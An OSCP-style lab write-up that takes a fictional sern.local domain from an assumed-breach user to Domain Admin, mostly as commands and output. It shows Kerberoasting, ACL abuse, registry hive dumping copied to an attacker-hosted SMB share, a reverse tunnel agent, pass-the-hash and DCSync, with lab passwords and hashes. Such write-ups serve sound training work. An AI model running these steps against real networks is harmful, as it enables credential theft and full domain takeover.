# Messenger — OSCP-Style Lab Writeup

**Difficulty:** Medium  
**Targets:**
- DC01: `10.1.79.164`
- FILESRV01: `10.1.5.217`
- MSGSRV01: `10.1.148.68`

**Domain:** `sern.local`

**Objective:** Escalate from the assumed-breach user `kyoma` to Domain Administrator on `sern.local`.

---

## 1. Reconnaissance

### 1.1. Port Scanning

A full TCP scan with service detection was performed against all three hosts.

**DC01 — 10.1.79.164**

Exposed services:

- DNS (53)
- Kerberos (88)
- LDAP (389/636/3268)
- SMB (445)
- RDP (3389)
- WinRM (5985)
- .NET Message Framing (9389)

SMB signing was enabled and required.

**FILESRV01 — 10.1.5.217**

Exposed services:

- RPC (135)
- SMB (445)
- RDP (3389)
- WinRM (5985)

SMB signing was not required.

**MSGSRV01 — 10.1.148.68**

Exposed services:

- NetBIOS (139)
- SMB (445)
- RDP (3389)
- WinRM (5985)

SMB signing was not required.

The RDP certificate details identified the domain as `sern.local`, with the following computer names:

- DC01
- FILESRV01
- MSGSRV01

### 1.2. Host Resolution and Share Enumeration

The starting credentials were verified against DC01:

```bash
nxc smb 10.1.79.164 -u kyoma -p 'FutureGadget17'
```

![alt text](image.png)

A hosts file was generated and appended to `/etc/hosts` so that `dc01.sern.local` resolved correctly:

```bash
nxc smb 10.1.79.164 -u kyoma -p 'FutureGadget17' --generate-hosts-file /tmp/hosts
sudo sh -c 'cat /tmp/hosts >> /etc/hosts'
```

![alt text](image-1.png)

Share enumeration showed `DEV` and `HR` on FILESRV01, but `kyoma` did not have permissions to access either share.

Domain user enumeration returned eight accounts:

- Administrator
- Guest
- krbtgt
- kyoma
- nae
- moeka
- braun
- svc_backup

At this point, there was no direct path from `kyoma` to any sensitive share or host. This indicated that credential discovery through Kerberos and ACL abuse would be necessary.

---

## 2. Kerberoastable Service Account

With DNS resolution working, `GetUserSPNs` was executed to identify accounts with Service Principal Names (SPNs):

```bash
impacket-GetUserSPNs 'sern.local/kyoma:FutureGadget17' -dc-host dc01.sern.local -request
```

![alt text](image-2.png)

The output showed a single SPN:

```text
LegacyBackup/sern.local
```

It was associated with the `svc_backup` account.

The TGS-REP hash was saved to `svc_backup.hash` and cracked using Hashcat with the rockyou wordlist:

```bash
hashcat -m 13100 svc_backup.hash /usr/share/wordlists/rockyou.txt
```

The recovered password was:

```text
ibm.2000
```

![alt text](image-3.png)

This provided a second domain user with a known password. Although the account did not have remote access, its group memberships and ACL permissions could potentially be abused without requiring an interactive shell.

---

## 3. Adding svc_backup to FILE MANAGEMENT

The `svc_backup` account held `GenericWrite` permissions over the `FILE MANAGEMENT` group.

Using `bloodyAD`, `svc_backup` was added to the group.

![alt text](image-4.png)

```bash
bloodyAD --host DC01.sern.local -d sern.local -u 'svc_backup' -p 'ibm.2000'
add groupMember 'CN=FILE MANAGEMENT,OU=GROUPS,DC=SERN,DC=LOCAL' svc_backup
```

![alt text](image-5.png)

Re-enumerating shares as `svc_backup` showed `READ` and `WRITE` access to both `DEV` and `HR` on FILESRV01:

```bash
nxc smb 10.1.5.217 -u svc_backup -p 'ibm.2000' --shares
```

The important attack chain was:

1. `svc_backup` had `GenericWrite` over the `FILE MANAGEMENT` group.
2. The group had permissions on the `DEV` and `HR` shares.
3. Adding `svc_backup` to the group transferred the group's share access to the account.

---

## 4. Credential Discovery on the DEV Share

The `DEV` share contained several notebook files, including `ipython_notebook_config.py`.

The file was downloaded using `smbclient`:

```bash
smbclient //10.1.5.217/DEV -U 'sern.local\svc_backup%ibm.2000'
get ipython_notebook_config.py
```

![alt text](image-6.png)

Reading the configuration file revealed a plaintext password:

```python
password = "ChipmunKid314"
```

![alt text](image-7.png)

This password was sprayed across domain users over SMB:

```bash
nxc smb 10.1.79.164 -u nae moeka braun kyoma svc_backup Administrator -p 'ChipmunKid314'
```

![alt text](image-8.png)

The password matched the `nae` account.

WinRM access to FILESRV01 was then confirmed:

```bash
nxc winrm 10.1.5.217 -u nae -p 'ChipmunKid314'
```

The result showed `(Pwn3d!)`, confirming that the account had remote access.

An Evil-WinRM session was opened as `nae`.

![alt text](image-9.png)

The attack chain was:

1. `svc_backup` obtained access to the DEV share.
2. A configuration file exposed a reusable plaintext password.
3. The password matched the `nae` account.
4. The `nae` account provided WinRM access to FILESRV01.

This moved the attack from domain-level share access to interactive host access.

---

## 5. FILESRV01: Backup Privilege Abuse

Inside the WinRM shell, `nae` did not have any useful privileges.

However, the `svc_backup` account held `SeBackupPrivilege`.

RunasCs was uploaded through Evil-WinRM to execute commands as `svc_backup`.

Download: [RunasCs Releases](https://github.com/antonioCoco/RunasCs/releases/latest)

```powershell
upload /home/kali/Downloads/ligolo/RunasCs.exe C:/temp/RunasCs.exe
```

![alt text](image-10.png)

### 5.1. Privilege Verification

The privileges of `svc_backup` were verified using RunasCs:

```cmd
C:\temp\RunasCs.exe svc_backup ibm.2000 "cmd /c whoami /priv" --bypass-uac
```

![alt text](image-11.png)

The output confirmed the following privileges:

- `SeBackupPrivilege`
- `SeRestorePrivilege`

### 5.2. Extracting SAM and SYSTEM Hives

The SAM and SYSTEM registry hives were saved to `C:\temp` while executing commands as `svc_backup`:

```cmd
C:\temp\RunasCs.exe svc_backup ibm.2000 "cmd /c reg save hklm\sam C:\temp\sam.hive & reg save hklm\system C:\temp\System.hive" --bypass-uac
```

![alt text](image-12.png)

Because the SYSTEM hive was approximately 19 MB, the Evil-WinRM download failed during the transfer.

An SMB server was started on the attacker machine instead:

```bash
impacket-smbserver share /tmp/smb -smb2support
```

![alt text](image-13.png)

From the WinRM shell, both registry hives were copied to the attacker-hosted SMB share:

```cmd
copy C:\temp\System.hive \\10.200.147.26\share\System.hive
copy C:\temp\sam.hive \\10.200.147.26\share\sam.hive
```

![alt text](image-14.png)

### 5.3. Dumping Local Credentials

The registry hives were dumped locally using Impacket:

```bash
impacket-secretsdump -sam /tmp/smb/sam.hive -system /tmp/smb/System.hive local
```

![alt text](image-15.png)

The dump revealed the local Administrator hash and the `moeka` NTLM hash:

```text
moeka:1000:aad3b435b51404eeaad3b435b51404ee:3db7b1172736f9269dc00118e536a07b:::
```

The important attack chain was:

1. `nae` provided WinRM access to FILESRV01 but lacked the privileges required to extract registry hives.
2. `svc_backup` had `SeBackupPrivilege` but did not have WinRM access.
3. RunasCs allowed commands to be executed as `svc_backup` within the existing `nae` session.
4. The SAM and SYSTEM hives were extracted.
5. The resulting credential dump provided the `moeka` NTLM hash.

---

## 6. MSGSRV01: Pass-the-Hash and Credential Discovery

The `moeka` NTLM hash recovered from FILESRV01 was used for a Pass-the-Hash WinRM login to MSGSRV01.

First, the credentials were validated:

```bash
nxc winrm 10.1.148.68 -u moeka -H '3db7b1172736f9269dc00118e536a07b'
```

An Evil-WinRM session was then established:

```bash
evil-winrm -i 10.1.148.68 -u moeka -H '3db7b1172736f9269dc00118e536a07b'
```

![alt text](image-16.png)

### 6.1. Application Credential Discovery

On the desktop, a file named `reminders.xls` was found and downloaded.

Parsing the spreadsheet revealed two passwords:

```text
SoTextMeMaybe2026!
Password123!Oops
```

![alt text](image-17.png)

### 6.2. Enumerating Output Messenger Services

Netstat on MSGSRV01 showed a cluster of listening ports associated with the Output Messenger service:

```text
14118
14119
14121
14122
14123
14131
14132
14133
14135
```

![alt text](image-18.png)

The attack chain was:

1. The local `moeka` hash recovered from FILESRV01 was valid on MSGSRV01.
2. Pass-the-Hash provided access to MSGSRV01.
3. The desktop contained an application-related spreadsheet.
4. The spreadsheet exposed credentials that could be used to access the Output Messenger application.

---

## 7. Ligolo-ng Pivot to Output Messenger

**Tool:** [Ligolo-ng Releases](https://github.com/nicocha30/ligolo-ng/releases)

![alt text](image-19.png)

Port `14123` was bound to HTTP.sys and served the Output Messenger web interface.

However, the Windows Firewall blocked external access.

A Ligolo-ng agent was uploaded to MSGSRV01 and connected back to the attacker machine.

### 7.1. Starting the Ligolo-ng Proxy

On the Kali machine, the proxy was started:

```bash
sudo ./proxy -selfcert -laddr 0.0.0.0:11601
```

![alt text](image-20.png)

The Windows proxy agent was uploaded to `C:\temp` on MSGSRV01 and executed to establish a connection to the attacker machine:

```cmd
C:\temp\agent.exe -connect 10.200.147.26:11601 -ignore-cert
```

![alt text](image-21.png)

### 7.2. Creating the Tunnel

The Ligolo-ng proxy was restarted with `sudo` because TUN interface creation initially failed with a permission error.

The tunnel was created and routed to `240.0.0.1/32`:

```text
session
ifcreate --name winconn
route_add --name winconn --route 240.0.0.1/32
start --tun winconn
```

![alt text](image-22.png)

### 7.3. Enumerating the Internal Service

The tunnel interface and Output Messenger service were enumerated:

```bash
ip addr show winconn

nmap -A -Pn -p14123,14122,14118,14119,14121,14132 240.0.0.1

curl -i -s http://240.0.0.1:14123/ombro/index.html | head -30
```

The tunnel interface was successfully created:

```text
20: winconn: <POINTOPOINT,MULTICAST,NOARP,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UNKNOWN group default qlen 500
    link/none
    inet6 fe80::186f:74ca:3364:5273/64 scope link stable-privacy proto kernel_ll
       valid_lft forever preferred_lft forever
```

Nmap identified the following services:

```text
PORT      STATE SERVICE     VERSION
14118/tcp open  ssl/unknown
| ssl-cert: Subject: commonName=MSGSRV01/organizationName=Output Messenger Server
| Subject Alternative Name: DNS:MSGSRV01, DNS:localhost, IP Address:127.0.0.1
| fingerprint-strings:
|_    Ouput Messenger Server - Switching Server V3.0.2.0

14119/tcp open  ssl/unknown
| ssl-cert: Subject: commonName=MSGSRV01/organizationName=Output Messenger Server

14121/tcp open  unknown

14122/tcp open  unknown
| fingerprint-strings:
|_    Ouput Messenger Server - Switching Server V3.0.2.0

14123/tcp open  http
| http-server-header: Microsoft-HTTPAPI/2.0
| http-title: Output Messenger
|_Requested resource was http://240.0.0.1:14123/ombro/index.html

14132/tcp open  unknown
```

![alt text](image-23.png)

### 7.4. Accessing the Output Messenger Web Interface

The Output Messenger page became reachable through the Ligolo-ng tunnel:

```bash
curl -i -s http://240.0.0.1:14123/ombro/index.html
```

![alt text](image-24.png)

The response returned HTTP `200 OK` with the title `Output Messenger`.

This pivot was necessary because the service was filtered from the attacker network, even though it was listening on the internal host. The tunnel placed the attacker in a position to access the internal service.

---

## 8. HelpDesk Chat Disclosure

The Output Messenger web interface was accessed through a browser.

The login credentials were:

```text
Username: moeka
Password: SoTextMeMaybe2026!
```

After logging in, the HelpDesk chat room contained a thread with domain-join instructions and plaintext credentials for the `Braun` account.

![alt text](image-25.png)

The disclosed credentials were:

```text
Username: Braun
Password: ILov3CRTBr4unTube!
```

### 8.1. Validating Braun Credentials

The credentials were verified against DC01 using NetExec:

```bash
nxc smb 10.1.79.164 -u Braun -p 'ILov3CRTBr4unTube!'
```

Output:

```text
SMB  10.1.79.164  445  DC01  [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:sern.local) (signing:True) (SMBv1:None) (Null Auth:True)
SMB  10.1.79.164  445  DC01  [+] sern.local\Braun:ILov3CRTBr4unTube!
```

![alt text](image-26.png)

The attack chain was:

1. The `moeka` account provided access to MSGSRV01.
2. The desktop spreadsheet exposed the Output Messenger credentials.
3. The Output Messenger application provided access to the HelpDesk chat room.
4. The HelpDesk conversation disclosed the domain account credentials for `Braun`.

This was the pivot from host compromise to a domain identity with meaningful ACL permissions.

---

## 9. Domain Escalation via WriteDacl

BloodHound data collected earlier showed that `Braun` held `WriteDacl` permissions over the domain.

Using `bloodyAD`, DCSync rights were granted to the `Braun` account:

```bash
bloodyAD --host DC01.sern.local -d sern.local -u 'Braun' -p 'ILov3CRTBr4unTube!'
add dcsync 'CN=BRAUN,CN=USERS,DC=SERN,DC=LOCAL'
```

![alt text](image-27.png)

### 9.1. Performing DCSync

DCSync was then executed to dump domain credentials:

```bash
impacket-secretsdump 'sern.local/Braun:ILov3CRTBr4unTube!@10.1.79.164'
```

![alt text](image-28.png)

The dump yielded the domain Administrator NTLM hash:

```text
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9fff01c23d9f670194854a646b6eb554:::
```

The attack chain was:

1. `Braun` did not initially have DCSync permissions.
2. However, the account held `WriteDacl` over the domain object.
3. This permission allowed modification of the domain object's ACL.
4. DCSync rights were granted to `Braun`.
5. Impacket secretsdump retrieved the domain credential hashes.
6. The Administrator NTLM hash was recovered.

This completed the domain credential compromise.

---

## 10. DC01: Administrator Access

The Administrator NTLM hash was used for a Pass-the-Hash WinRM login to DC01.

First, the credentials were validated:

```bash
nxc winrm 10.1.79.164 -u Administrator -H '9fff01c23d9f670194854a646b6eb554'
```

An Evil-WinRM session was then established:

```bash
evil-winrm -i 10.1.79.164 -u Administrator -H '9fff01c23d9f670194854a646b6eb554'
```

![alt text](image-29.png)

The root flag was successfully read from the Administrator desktop.

---

## 11. Attack Path Summary

The complete attack chain from the initial assumed-breach account to Domain Administrator was:

```text
kyoma
  |
  | Kerberoasting
  v
svc_backup
  |
  | GenericWrite over FILE MANAGEMENT
  v
FILE MANAGEMENT Group Membership
  |
  | DEV Share Access
  v
ipython_notebook_config.py
  |
  | Plaintext Password Discovery
  v
nae
  |
  | WinRM Access to FILESRV01
  | RunasCs + SeBackupPrivilege
  v
SAM / SYSTEM Hive Extraction
  |
  | secretsdump
  v
moeka NTLM Hash
  |
  | Pass-the-Hash
  v
MSGSRV01
  |
  | reminders.xls
  v
Output Messenger Credentials
  |
  | Ligolo-ng Pivot
  v
Output Messenger HelpDesk
  |
  | Plaintext Credential Disclosure
  v
Braun
  |
  | WriteDacl over Domain
  | Grant DCSync Rights
  v
DCSync
  |
  | Administrator NTLM Hash
  v
Domain Administrator
  |
  | Pass-the-Hash / WinRM
  v
DC01 — Domain Compromise
```
